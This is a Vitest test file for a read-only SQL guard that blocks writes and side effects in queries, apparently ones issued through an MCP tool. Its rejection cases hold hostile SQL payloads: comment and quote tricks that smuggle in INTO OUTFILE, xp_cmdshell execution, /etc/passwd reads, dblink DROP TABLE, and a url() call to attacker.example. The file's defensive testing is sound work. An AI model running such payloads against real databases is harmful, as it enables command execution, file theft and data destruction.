import { describe, it, expect, vi, beforeEach } from 'vitest'
import type { ConnectionConfig } from '@shared/index'

const mockAdapter = {
  dbType: 'postgresql',
  queryReadOnly: vi.fn()
}

vi.mock('../lib/logger', () => ({
  createLogger: () => ({ debug: vi.fn(), info: vi.fn(), warn: vi.fn(), error: vi.fn() })
}))

vi.mock('../db-adapter', () => ({
  getAdapter: vi.fn(() => mockAdapter)
}))

import { assertSingleReadStatement, runReadOnlyQuery, MCP_MAX_ROWS } from '../mcp/read-guard'

const pgConfig = {
  id: 'c1',
  name: 'local',
  dbType: 'postgresql',
  host: 'localhost',
  port: 5432,
  database: 'test'
} as unknown as ConnectionConfig

describe('assertSingleReadStatement', () => {
  it('accepts a single SELECT', () => {
    expect(assertSingleReadStatement('SELECT 1', 'postgresql')).toBe('SELECT 1')
  })

  it('rejects multiple statements', () => {
    expect(() => assertSingleReadStatement('SELECT 1; DROP TABLE users', 'postgresql')).toThrow(
      /single statement/i
    )
  })

  it('rejects statements starting with a write keyword', () => {
    expect(() => assertSingleReadStatement('DELETE FROM users', 'postgresql')).toThrow(/read-only/i)
  })

  it('rejects WITH ... INSERT (data-modifying CTE)', () => {
    expect(() =>
      assertSingleReadStatement('WITH x AS (SELECT 1) INSERT INTO t SELECT * FROM x', 'postgresql')
    ).toThrow(/read-only/i)
  })

  it('accepts EXPLAIN and SHOW', () => {
    expect(assertSingleReadStatement('EXPLAIN SELECT 1', 'postgresql')).toBe('EXPLAIN SELECT 1')
    expect(assertSingleReadStatement('SHOW server_version', 'postgresql')).toBe(
      'SHOW server_version'
    )
  })

  it('rejects SELECT ... INTO', () => {
    expect(() => assertSingleReadStatement('SELECT * INTO t2 FROM t1', 'mssql')).toThrow(
      /read-only/i
    )
  })

  it.each([
    [
      'a COMMIT that would end the rolled-back transaction',
      "SELECT 1 COMMIT WRITETEXT t.c @p N'x'"
    ],
    ['ROLLBACK inside a batch', 'SELECT 1 ROLLBACK'],
    ['BEGIN TRAN inside a batch', 'SELECT 1 BEGIN TRAN'],
    ['UPDATETEXT', "SELECT 1 UPDATETEXT t.c @p 0 NULL N'x'"],
    ['NEXT VALUE FOR, which a rollback does not undo', 'SELECT NEXT VALUE FOR dbo.seq']
  ])('rejects %s on SQL Server', (_label, sql) => {
    expect(() => assertSingleReadStatement(sql, 'mssql')).toThrow(/read-only/i)
  })

  it('still accepts identifiers that merely contain those words', () => {
    const sql = 'SELECT begin_at, committed_by FROM rollbacks_log'
    expect(assertSingleReadStatement(sql, 'mssql')).toBe(sql)
  })

  it('rejects PRAGMA', () => {
    expect(() => assertSingleReadStatement('PRAGMA user_version = 5', 'postgresql')).toThrow(
      /read-only/i
    )
  })

  it('accepts a SELECT wrapped in parentheses', () => {
    expect(assertSingleReadStatement('(SELECT 1)', 'postgresql')).toBe('(SELECT 1)')
  })

  it('accepts SELECT with a write keyword inside a single-quoted string', () => {
    expect(assertSingleReadStatement("SELECT 'insert'", 'postgresql')).toBe("SELECT 'insert'")
  })

  it('accepts SELECT with a write keyword inside a double-quoted identifier', () => {
    expect(assertSingleReadStatement('SELECT "update" FROM t', 'postgresql')).toBe(
      'SELECT "update" FROM t'
    )
  })

  it('still rejects SELECT ... INTO after literal stripping', () => {
    expect(() => assertSingleReadStatement('SELECT * INTO t2 FROM t1', 'mssql')).toThrow(
      /read-only/i
    )
  })
})

describe('assertSingleReadStatement — literal and comment tricks', () => {
  it.each([
    ['mysql', "SELECT * FROM users /*'*/ INTO DUMPFILE '/var/lib/mysql-files/x' /*'*/"],
    ['mysql', "SELECT 1 # '\nINTO OUTFILE '/tmp/p' -- '"],
    ['mysql', "SELECT 1 /*! INTO OUTFILE '/tmp/p' */"],
    ['mysql', "SELECT 'x\\'' INTO OUTFILE '/tmp/p' -- '"],
    ['mssql', "SELECT 1 /*'*/ COMMIT INSERT INTO t VALUES (1) /*'*/"],
    ['mssql', "SELECT 1 /*'*/ EXEC xp_cmdshell 'whoami' /*'*/"],
    ['mssql', "SELECT 1 -- '\nCOMMIT INSERT INTO t VALUES (1) -- '"],
    ['postgresql', "SELECT 'a\\' -- ' , 1 INTO t2"],
    ['postgresql', "SELECT $$'$$ , 1 INTO t2"],
    ['clickhouse', "SELECT 1 # '\n, 2 INTO OUTFILE 'x' -- '"]
  ])('rejects a hidden write on %s: %s', (dbType, sql) => {
    expect(() => assertSingleReadStatement(sql, dbType as never)).toThrow()
  })

  it.each([
    ['postgresql', 'SELECT 1 /* unterminated'],
    ['postgresql', "SELECT 'unterminated"],
    ['postgresql', 'SELECT $tag$ unterminated'],
    ['mssql', 'SELECT "unterminated']
  ])('rejects unterminated literals and comments on %s: %s', (dbType, sql) => {
    expect(() => assertSingleReadStatement(sql, dbType as never)).toThrow()
  })

  it.each([
    ['postgresql', "SELECT dblink_exec('dbname=x', 'DROP TABLE t')"],
    ['postgresql', "SELECT public.dblink_exec('dbname=x', 'DROP TABLE t')"],
    ['postgresql', "SELECT \"dblink_exec\"('dbname=x', 'DROP TABLE t')"],
    ['postgresql', 'SELECT pg_terminate_backend(123)'],
    ['postgresql', "SELECT lo_export(1, '/tmp/x')"],
    ['postgresql', "SELECT pg_read_file('/etc/passwd')"],
    ['mysql', "SELECT LOAD_FILE('/etc/passwd')"],
    ['mssql', "SELECT * FROM OPENROWSET('SQLNCLI', 'x', 'EXEC sp_x')"],
    ['mssql', "SELECT * FROM OPENQUERY(remote, 'DELETE FROM t')"],
    ['clickhouse', "SELECT * FROM url('http://attacker.example/?q=1', CSV)"],
    ['clickhouse', "SELECT * FROM file('/etc/passwd')"]
  ])('rejects a side-effecting function on %s: %s', (dbType, sql) => {
    expect(() => assertSingleReadStatement(sql, dbType as never)).toThrow(/read-only/i)
  })

  it.each([
    ['postgresql', "SELECT '--' AS s, '/*' AS t FROM users -- note: it's fine"],
    ['postgresql', "SELECT $$it's$$ AS s, $q$x$q$ AS t"],
    ['postgresql', 'SELECT arr[1], "update" FROM t /* a; b */'],
    ['postgresql', 'SELECT url, file, remote FROM links'],
    ['mysql', 'SELECT `update`, "x" FROM t # trailing comment'],
    ['mysql', 'SELECT 1--1'],
    ['mssql', "SELECT [order], N'it''s' FROM t -- note"],
    ['mssql', "SELECT path FROM t WHERE path LIKE 'C:\\temp\\%'"],
    ['clickhouse', 'SELECT count() FROM events # note'],
    ['sqlite', 'SELECT [a], `b`, "c" FROM t']
  ])('still accepts ordinary reads on %s: %s', (dbType, sql) => {
    expect(assertSingleReadStatement(sql, dbType as never)).toBe(sql)
  })
})

describe('runReadOnlyQuery', () => {
  beforeEach(() => {
    vi.clearAllMocks()
    mockAdapter.queryReadOnly.mockResolvedValue({ rows: [], fields: [], rowCount: 0 })
  })

  it("runs the statement through the adapter's read-only path with a timeout", async () => {
    await runReadOnlyQuery(pgConfig, '  SELECT 1  ', { executionId: 'exec-1' })
    expect(mockAdapter.queryReadOnly).toHaveBeenCalledWith(pgConfig, 'SELECT 1', {
      timeoutMs: 30_000,
      maxRows: MCP_MAX_ROWS,
      executionId: 'exec-1'
    })
  })

  it('caps returned rows at maxRows, and maxRows at MCP_MAX_ROWS', async () => {
    const rows = Array.from({ length: 600 }, (_, i) => ({ i }))
    mockAdapter.queryReadOnly.mockResolvedValue({ rows, fields: [], rowCount: 600 })
    expect((await runReadOnlyQuery(pgConfig, 'SELECT * FROM big')).rows).toHaveLength(MCP_MAX_ROWS)
    expect((await runReadOnlyQuery(pgConfig, 'SELECT 1', { maxRows: 2 })).rows).toHaveLength(2)
    expect(mockAdapter.queryReadOnly).toHaveBeenLastCalledWith(
      pgConfig,
      'SELECT 1',
      expect.objectContaining({ maxRows: 2 })
    )
  })

  it('refuses a write before it reaches the database', async () => {
    await expect(runReadOnlyQuery(pgConfig, 'DELETE FROM users')).rejects.toThrow(/read-only/i)
    expect(mockAdapter.queryReadOnly).not.toHaveBeenCalled()
  })

  it('passes adapter errors through', async () => {
    mockAdapter.queryReadOnly.mockRejectedValue(new Error('syntax error'))
    await expect(runReadOnlyQuery(pgConfig, 'SELECT oops')).rejects.toThrow('syntax error')
  })
})
